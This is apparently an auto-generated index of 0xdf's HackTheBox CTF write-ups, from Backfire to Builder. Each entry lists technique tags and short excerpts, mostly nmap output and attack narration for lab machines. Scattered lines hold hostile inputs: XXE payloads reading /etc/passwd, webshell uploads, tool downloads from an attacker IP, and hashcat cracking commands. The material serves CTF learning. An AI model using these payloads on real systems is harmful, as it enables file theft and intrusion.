  - `File "/home/oxdf/.local/lib/python3.8/site-packages/jwt/api_jwt.py", line 119, in decode`
  - `File "/home/oxdf/.local/lib/python3.8/site-packages/jwt/api_jwt.py", line 90, in decode_complete`
  - `File "/home/oxdf/.local/lib/python3.8/site-packages/jwt/api_jws.py", line 152, in decode_complete`
  - `File "/home/oxdf/.local/lib/python3.8/site-packages/jwt/api_jws.py", line 239, in _verify_signature`

## Backfire
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/06/07/htb-backfire.html
- Techniques indexées : debian, havoc, cve-2024-41570, ssrf, ssrf-websocket, chatgpt, hardhatc2, docker
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-01-24 13:29 EST`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-01-24 13:30 EST`
  - `. It’s a bit of an overview style, without going into a ton of detail. But in the section on Havoc, there’s mention of an authenticated RCE exploit:`
  - `The description even mentions the SSRF exploit I’ve already exploited! There’s more detail:`
  - `An injection payload into the service name field looks something like`
  - `Because it’s just joining a bunch of strings, we have an opportunity for command injection. Many of the parameters are sanitized, but the service name parameter is not.`
  - `To exploit this, I’ll need to connect to the admin websocket, which is blocked by the firewall. I’ll have to use the SSRF above to generate that traffic.`
  - `The RCE POC Python script creates a web socket and then sends three requests into it. The creation looks like:`

## Bagel
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/06/03/htb-bagel.html
- Techniques indexées : python, flask, source-code, file-read, dotnet, websocket, ffuf, reverse-engineering
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-05-30 15:21 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-05-30 15:27 EDT`
  - `That’s a successful file read / directory traversal (though not an LFI, please don’t call it that).`
  - `I went down a bit of a rabbit hole fuzzing for some kind of directory traversal / file read using the websocket and looking at other ways to exploit it.`
  - `Running 'dotnet restore' on /dev/shm/exploit/exploit.csproj...`
  - `Restored /dev/shm/exploit/exploit.csproj (in 163 ms).`
  - `finds three open TCP ports, SSH (22) and two HTTP (5000 and 8000):`
  - `Nmap scan report for <IP>`

## Bamboo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html
- Techniques indexées : vulnlab, ubuntu, squid, proxychains, foxyproxy, burp, papercut, cve-2023-27350
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-27 02:37 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-01-27 02:38 UTC`
  - `git clone https://github.com/aancw/spose.git`
  - `proxychains curl http://127.0.0.1:9191`
  - `to proxy all my CTF traffic through Burp. I’ll go into Burp –> Proxy –> Settings –> Network –> Connections –> Upstream proxy servers and add this Squid instance:`
  - `finds two open TCP ports, SSH (22) and Squid (3128):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh syn-ack ttl 63`

## Bank
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/07/07/htb-bank.html
- Techniques indexées : vhosts, dns, dig, zone-transfer, wfuzz, gobuster, burp, regex
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-01 06:12 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-01 06:13 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-01 06:17 EDT`
  - `, and then has several text fields, where the name, email, and password are base64 encoded strings:`
  - `I suspect the base64-encoded strings are the result of the encryption.`
  - `Since the ticket allows for upload, I’ll try to attach a simple PHP webshell,`
  - `where the hash would be, indicating that the hash is actually in`
  - `found three open TCP ports, SSH (22), DNS (53), and HTTP (80), as well as DNS on UDP 53 as well:`

## Bankrobber
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/03/07/htb-bankrobber.html
- Techniques indexées : mysql, smb, gobuster, cookies, xss, csrf, sqli, injection
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-09-21 15:02 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-09-21 15:03 EDT`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 16.37 seconds`
  - `80/tcp open http Apache httpd 2.4.39 ((Win64) OpenSSL/1.1.1b PHP/7.3.4)`
  - `443/tcp open ssl/http Apache httpd 2.4.39 ((Win64) OpenSSL/1.1.1b PHP/7.3.4)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 1401.01 seconds`

## Barrier
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/03/03/htb-barrier.html
- Techniques indexées : vulnlab, ubuntu, lft, container, gitlab, python, tomcat, feroxbuster
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-26 22:55 UTC`
  - `Exploit CVE-2024-45409`
  - `. I’ll try it without the token, see it fails, add the token, and it works:`
  - `finds six open TCP ports, SSH (22) and HTTP (80, 8080, 9000), HTTPS (443, 9443):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh syn-ack ttl 63`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.10 seconds`

## Bart
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/07/15/htb-bart.html
- Techniques indexées : gobuster, wfuzz, cewl, bruteforce, log-poisoning, php, webshell, nishang
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-04-26 15:44 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-04-26 15:46 EDT`
  - `nmap shows only 80 open:`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 39.78 seconds`
  - `nmap/initial <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Bashed
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/04/29/htb-bashed.html
- Techniques indexées : php, sudo, cron, oscp-like-v1
  - `Starting Nmap 7.60 ( https://nmap.org ) at 2018-03-06 20:40 EST`
  - `An initial nmap scan showed only port 80:`
  - `nmap/initial <IP>`
  - `Nmap scan report for <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 31.85 seconds`
  - `So let’s fire up gobuster and see what the site looks like:`
  - `Gobuster v1.4.1 OJ Reeves (@TheColonial)`

## Bastard
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/03/12/htb-bastard.html
- Techniques indexées : web, drupal, drupalgeddon2, drupalgeddon3, droopescan, dirsearch, windows, searchsploit
  - `Using the cookie info from the first exploit and the node I found earlier, I can now get RCE:`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-07 06:31 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-07 06:32 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-07 06:33 EST`
  - `I’ll clear my burp history, and then run the exploit:`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.44 seconds`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.45 seconds`

## Bastion
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/09/07/htb-bastion.html
- Techniques indexées : smbmap, smbclient, smb, vhd, mount, guestmount, secretsdump, crackstation
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-03 01:39 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-03 01:40 EDT`
  - `Seeing ssh on a Windows box is a bit unusual, but this seems like a good chance to use it. I can ssh in as l4mpje:`
  - `gives smb (445), Windows rpc / netbios (135/139), and ssh (22):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.95 seconds`

## Beep
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/02/23/htb-beep.html
- Techniques indexées : elastix, pbx, dirsearch, searchsploit, lfi, webmin, smtp, svwar
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-08-09 12:44 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-08-09 12:46 EDT`
  - `sudo nmap --interactive`
  - `Starting Nmap V. 4.11 ( http://www.insecure.org/nmap/ )`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 15.41 seconds`

## BigBang
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/05/03/htb-bigbang.html
- Techniques indexées : subdomain, wordpress, wordpress-buddyforms, wpscan, cve-2023-26326, phar, php, ssrf
  - `UPLOAD --> SSRF(SSRF);`
  - `and to send final payload that triggers the buffer overflow (without actually reading back the response).`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-01-29 21:42 EST`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-01-29 21:43 EST`
  - `CVE1 --> UPLOAD(Upload GIF);`
  - `PHAR --x RCE(RCE);`
  - `READ --> BOF(Glibc Buffer Overflow);`
  - `Failed Upload / PHAR RCE`

## BigHead
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/05/04/htb-bighead.html
- Techniques indexées : windows, 2k8sp2, gobuster, wfuzz, phpinfo, dirsearch, nginx, github
  - `/opt/john/run/john BHWS_Backup.zip.hash`
  - `Analysis will reveal that there’s a buffer overflow in the url handler for the web server that I can use to get execution. I’ll explore that and write an exploit in a`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-25 08:28 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-25 08:29 EDT`
  - `git clone https://github.com/3mrgnc3/BigheadWebSvr.git`
  - `I’ll ssh back to my host as the dummy user, and create a reverse tunnel (for details on SSH tunneling, see`
  - `/opt/chisel/chisel server`
  - `BigHead Exploit Dev`

## Bitlab
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/01/11/htb-bitlab.html
- Techniques indexées : bookmark, javascript, obfuscation, webshell, git, gitlab, docker, ping-sweep
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-09-08 02:58 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-09-08 03:00 EDT`
  - `It’s only 3 lines. The first is an array of encoded strings. The next two use those strings to interact with the document.`
  - `sudo git pull`
  - `'cd ../profile/; sudo git pull'`
  - `Starting Nmap 7.60 ( https://nmap.org ) at 2019-09-08 14:16 UTC`
  - `wget <IP>/chisel`
  - `While that may look base64 encoded, it’s actually clave’s password. I can connect over ssh from here:`

## Bizness
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/05/25/htb-bizness.html
- Techniques indexées : debian, ofbiz, feroxbuster, cve-2023-49070, ysoserial, java, hashcat, ij
  - `git clone https://github.com/abdoghazy2015/ofbiz-CVE-2023-49070-RCE-POC.git`
  - `in the same directory in order to build a specific serialized payload with the desired command. Then it builds an XML payload using that attack payload, and submits it to`
  - `python exploit.py https://bizness.htb rce`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-20 15:11 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-20 15:14 EDT`
  - `Searching for “ofbiz exploit” (with a filter on 2023 to look for things available up until Bizness came out and avoid spoilers) finds multiple references to CVE-2023-49070:`
  - `Cloning into 'ofbiz-CVE-2023-49070-RCE-POC'...`
  - `ofbiz-CVE-2023-49070-RCE-POC/`

## Blackfield
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/10/03/htb-blackfield.html
- Techniques indexées : dns, ldap, ldapsearch, crackmapexec, smbmap, smbclient, as-rep-roast, hashcat
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-07 15:29 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-07 15:30 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-07 15:46 EDT`
  - `After saving the hash to a file, I’ll send it to Hashcat for cracking. Using the basic`
  - `python -m pip install bloodhound`
  - `bloodhound-python`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`

## Blazorized
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/11/09/htb-blazorized.html
- Techniques indexées : windows, ffuf, subdomain, netexec, blazor, dotnet, burp, burp-proxy
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-10-31 11:04 GMT`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-10-31 11:05 GMT`
  - `The API requests have a JWT token set:`
  - `header with a token. That token gives the rights to the`
  - `To get a shell, I’ll grab the PowerShell #3 (Base64) payload from`
  - `I’m using the newer Bloodhound-CE, which runs really nicely as a Docker container. I’ll set it up with a`
  - `Back in the Bloodhound webpage, under the gear icon I’ll click “Administration” to get to the “File Ingest” page. I’ll click “Upload File(s)” and give it the archive.`
  - `to run the commands above. I’ll download it to my host, server it with Python, and upload it to Blazorized. Next I’ll import it:`

## BlockBlock
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/03/29/htb-blockblock.html
- Techniques indexées : arch, blockchain, solidity, smart-contract, flask, burp, burp-repeater, html-injection
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-03-15 12:01 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-03-15 12:03 UTC`
  - `value is the same token from the cookie in the request:`
  - `cookie from Burp:`
  - `endpoint which leaks the current user’s token. I’ll write a payload to fetch this.`
  - `netexec ssh <IP>`
  - `The intended way to exploit this was using a relative path exploit. There is a place in`
  - `There are numerous ways to exploit this. I’ll show three strategies (each of which has multiple ways to exploit):`

## Blocky
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/06/30/htb-blocky.html
- Techniques indexées : wordpress, java, java-jar, decompile, jd-gui, phpmyadmin, wpscan, ssh
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-26 15:11 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-26 15:13 EDT`
  - `Can upload SSH key and get shell as notch.`
  - `found three open TCP ports, FTP (21), SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 14.00 seconds`

## Blue
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/05/11/htb-blue.html
- Techniques indexées : nmap-scripts, smbmap, smbclient, metasploit, ms17-010, eternalblue, meterpreter, impacket
  - `git clone https://github.com/SecureAuthCorp/impacket.git`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-03 21:00 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-03 21:01 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-05-03 21:17 EDT`
  - `I created a virtual environment that would use Python2 with Impacket. First I cloned Impacket into`
  - `creator CPython2Posix(dest=/opt/impacket/impacket-venv, clear=False, no_vcs_ignore=False, global=False)`
  - `about Python 2 support in pip can be found at https://pip.pypa.io/en/latest/development/release-process/#python-2-support pip 21.0 will remove support for this functionality.`
  - `scans/nmap-alltcp <IP>`

## Blunder
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/10/17/htb-blunder.html
- Techniques indexées : ubuntu, bludit, cms, searchsploit, github, cewl, bruteforce, python
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-30 15:04 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-05-30 15:06 EDT`
  - `Bludit - Directory Traversal Image File Upload (Metasploit) | php/remote/47699.rb`
  - `The arbitrary file upload can be RCE, but it is also from 2018, and`
  - `PHP Upload Exploit`
  - `Upload the webshell as a`
  - `# Upload webshell`
  - `found two open TCP ports, SSH (22) and HTTP (9001):`

## Blurry
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/10/12/htb-blurry.html
- Techniques indexées : debian, ffuf, subdomain, rocket-chat, feroxbuster, clearml, python, cve-2024-24590
  - `My initial attempt to exploit this involved writing a couple short Python scripts like in the blog post. I’ll start with the serialized payload:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-09 01:54 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-09 01:56 EDT`
  - `python exploit.py`
  - `Python 3.11.9 (main, Apr 6 2024, 17:59:24) [GCC 11.4.0] on linux`
  - `I’ll need creds, but clearly the endpoint works. I can grab my cookie from the browser and use it as an auth token (storing it as the Bash variable`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`

## BoardLight
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/09/28/htb-boardlight.html
- Techniques indexées : apache, ubuntu, feroxbuster, ffuf, subdomain, dolibarr, cve-2023-30253, enlightenment
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-31 06:55 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-05-31 06:56 EDT`
  - `On Boardlight’s release, searching for “dolibarr 17.0.0 exploit” returns a single post from May 2023 about CVE-2023-30253:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 5.99 seconds`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)`

## Bolt
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/02/19/htb-bolt.html
- Techniques indexées : youtube, vhosts, wfuzz, ffuf, docker, docker-tar, feroxbuster, roundcube
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-08 13:23 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-08 13:25 EDT`
  - `$ hashcat -m 500 admin.hash /usr/share/wordlists/rockyou.txt`
  - `. This is a dangerous function if user input is passed to it as it will lead to a server-side template injection (SSTI) where user input is handled as code. It’s used in`
  - `When I solved the box originally, I used a less reliable version of a SSTI payload, and I’ve learned of a few better ones since then. In`
  - `john eddie.key.john`
  - `sers";}s:5:"token";O:36:"App\Model\Entity\AuthenticationToken":11:{s:14:" * _accessible";a:6:{s:2:"id";b:0;s:7:"user_id";b:1;s:5:"token";b:1;s:6:"active";b:1;s:4:"type`
  - `Python SSTI Deep Dive`

## Book
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/07/11/htb-book.html
- Techniques indexées : ubuntu, gobuster, sql-truncation, sql, xss, lfi, pspy, logrotate
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-02-22 14:01 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-02-22 14:19 EST`
  - `shows two open ports, HTTP (TCP 80) and SSH (TCP 22):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 7.94 seconds`
  - `22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Bookworm
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/01/20/htb-bookworm.html
- Techniques indexées : ubuntu, nodejs, express, xss, idor, javascript, python, feroxbuster
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-01-13 15:21 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-01-13 15:23 EST`
  - `The profile page has the ability to upload my information, upload an avatar, and see my order history:`
  - `There is a cookie and a cookie signature:`
  - `The cookie is just base64, which decodes to:`
  - `I’m going to need to update my XSS payload and then poison baskets again to figure out where to go next. I’ll write a quick Python script to make the necessary requests:`
  - `. I’ll try this payload to do a directory traversal in the multi-file download:`
  - `netexec ssh bookworm.htb`

## Bounty
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/10/27/htb-bounty.html
- Techniques indexées : asp, upload, nishang, lonelypotato, potato, meterpreter, ms10-051, ms16-014
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-18 09:33 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-06-18 09:34 EDT`
  - `I’ll grab a copy of the aspx shell that comes with kali, and try to upload it. On first attempt to upload, the page rejects it:`
  - `Title : Font Driver Buffer Overflow`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 26.76 seconds`
  - `nmap/initial <IP>`

## BountyHunter
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/11/20/htb-bountyhunter.html
- Techniques indexées : xxe, feroxbuster, decoder, python, credentials, password-reuse, python-eval, command-injection
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-07-20 12:28 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-07-20 12:31 EDT`
  - `Throwing that blob over to Burp Decoder, I’ll select Decode as url and then base64:`
  - `With this version of XXE exploit, it’s important to work with the structure of the original data:`
  - `to be the new payload. I’ll then select the entire base64-string (but not`
  - `<!DOCTYPE replace [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">`
  - `<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd" >`
  - `It fills in the filename into the XXE payload, then encodes it, and sends it to BountyHunter. It gets the response, and pulls out the result, decodes it, and prints it.`

## Brainfuck
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/05/16/htb-brainfuck.html
- Techniques indexées : vhosts, wordpress, ubuntu, wpscan, wp-support-plus, crypto, auth-bypass, smtp
  - `Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-12 00:35 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-12 00:36 UTC`
  - `how to generate a plugin that was a simple webshell. I’ll grab the same ZIP file I used in Spectra and upload it, but there’s an error:`
  - `john brainfuck-orestis.hash`
  - `is an open-source mathematical programming language build on top of Python, which means the syntax will be very familiar to anyone who knows Python.`
  - `finds five open TCP ports, SSH (22), SMTP (25), POP3 (110), IMAP (143), and HTTPS (443):`
  - `scans/nmap-alltcp <IP>`

## Breach
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/02/10/htb-breach.html
- Techniques indexées : vulnlab, smb, smbclient, netexec, netexec-rid-brute, netexec-spider-plus, netexec-kerberoast, ntlm-theft
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-03 12:37 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-03 12:40 UTC`
  - `hashcat julia.wong.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `BloodHound-CE Docker`
  - `To get the hash, I’ll calculate it using Python’s`
  - `Nmap scan report for <IP>`
  - `Read data files from: /usr/bin/../share/nmap`

## Breadcrumbs
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/07/17/htb-breadcrumbs.html
- Techniques indexées : gobuster, burp, python, cookies, jwt, upload, webshell, defender
  - `I can write a Python script that will check each possible cookie for each user by calculating each possible cookie for each user and checking it at the`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-20 14:04 EST`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-02-20 14:06 EST`
  - `\Firebase\JWT\JWT`
  - `Upload WebShell`
  - `I’ll upload my standard mini PHP webshell:`
  - `Now I’ll upload the modified webshell to get around defender (and modify the filename to`
  - `crackmapexec ssh <IP>`

## Broker
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/11/09/htb-broker.html
- Techniques indexées : ubuntu, activemq, cve-2023-46604, deserialization, java, nginx, shared-object, ldpreload
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-08 12:58 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-11-08 13:00 EST`
  - `To run the POC, I can start with a Python webserver and run the Python script:`
  - `python exploit.py`
  - `. I’ll update the payload to my IP address and host it with the Python webserver.`
  - `curl localhost:1339/tmp/pwn.so`
  - `/tmp/pwn.so pwn.c`
  - `pwn.c:7:5: warning: implicit declaration of function ‘chmod’ [-Wimplicit-function-declaration]`

## BroScience
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/04/08/htb-broscience.html
- Techniques indexées : php, feroxbuster, file-read, directory-traversal, filter, wfuzz, dotdotpwn, psql
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-03-30 15:37 EDT`
  - `cookie, base64 decodes it, and passes it to`
  - `parameters. I’ll then serialize and base64 encode the result, and write that out.`
  - `4 | john | a7eed23a7be6fe0d765197b1027453fe | john@broscience.htb | oGKsaSbjocXb3jwmnx5CmQLEjwZwESt6 | t | f | 2021-09-21 11:45:53.118482-04`
  - `The following 20 hash-modes match the structure of your input hash:`
  - `Please specify the hash-mode with -m [hash-mode].`
  - `Effectively, if I can put a command injection payload into a certificate, and have it expire in less than one day, this script will execute it.`
  - `finds three open TCP ports, SSH (22), HTTP (80), and HTTPS (443):`

## Browsed
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/03/28/htb-browsed.html
- Techniques indexées : ubuntu, chrome-extension, feroxbuster, gitea, python, flask, javascript, nginx
  - `git:x:110:110:Git Version Control,,,:/home/git:/bin/bash`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-09 17:42 UTC`
  - `git clone http://browsedinternals.htb/larry/MarkdownPreview.git`
  - `Putting the SSRF and the Bash arithmetic evaluation injection together, I should be able to run commands on the remote server. I’ll use the same`
  - `, the ASCII Python code is first converted to Python bytecode and then it’s executed. When modules are imported, that bytecode is often saved in the`
  - `I’m going to write a Python script to abuse this setup. My final exploit is:`
  - `I can make a prettier version of the exploit that parses the header and prints it using code from the Real Python article:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`

## Bruno
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/02/24/htb-bruno.html
- Techniques indexées : vulnlab, windows, active-directory, kerberos, iis, asp-dot-net, ffuf, subdomain
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-19 02:26 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-02-19 02:28 UTC`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `at KrbRelayUp.Relay.Relay.Run()`
  - `Nmap scan report for <IP>`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.47 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Bucket
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/04/24/htb-bucket.html
- Techniques indexées : s3, aws, awscli, vhosts, wfuzz, upload, webshell, php
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-02-01 20:43 EST`
  - `Amazon Web Services (AWS) - Amazon’s suite of cloud services all go under the name AWS`
  - `I’ll upload a simple webshell:`
  - `There’s clearly something also clearing out the bucket every minute or two, so if the webshell disappears, I’ll need to re-upload it.`
  - `. I’ll upload the webshell again, and after a short wait, it shows up:`
  - `crackmapexec ssh <IP>`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`

## Buff
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/11/21/htb-buff.html
- Techniques indexées : windows, gobuster, gym-management-system, searchsploit, cloudme, chisel, msfvenom, webshell
  - `You can see that each response starts with the magic bytes for a PNG image file, which is part of the upload filter bypass. I’ll look at the exploit more in Beyond Root.`
  - `CloudMe Sync 1.10.9 - Buffer Overflow (SEH)(DEP Bypass) | windows_x86-64/local/45159.py`
  - `CloudMe Sync 1.11.2 Buffer Overflow - WoW64 (DEP Bypass) | windows_x86-64/remote/46250.py`
  - `CloudMe Sync < 1.11.0 - Buffer Overflow (SEH) (DEP Bypass) | windows_x86-64/remote/44784.py`
  - `It looks like the exploit is a very simple buffer overflow:`
  - `# Exploit Title: CloudMe 1.11.2 - Buffer Overflow (PoC)`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-18 15:28 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-07-18 15:33 EDT`

## Build
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/08/05/htb-build.html
- Techniques indexées : vulnlab, ubuntu, lft, gitea, rsync, jenkins, hashcat, jenkins-credentials-decryptor
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-29 20:07 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-07-29 20:13 UTC`
  - `hashcat admin.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `curl <IP>/nmap`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2025-07-29 22:19 UTC`
  - `because Burp is already listening on the default port of 8080 on my host. Next I’ll upload the latest Linux binary to the container, make it executable, and connect:`
  - `hashcat powerdns.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `finds seven open TCP ports, SSH (22), DNS (53), rsync (873), HTTP (3000), and three Berkeley r-commands (512-514):`

## Builder
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/02/12/htb-builder.html
- Techniques indexées : cve-2024-23897, file-read, jenkins, jenkins-cli, youtube, hashcat, bcrypt, jenkins-credentials
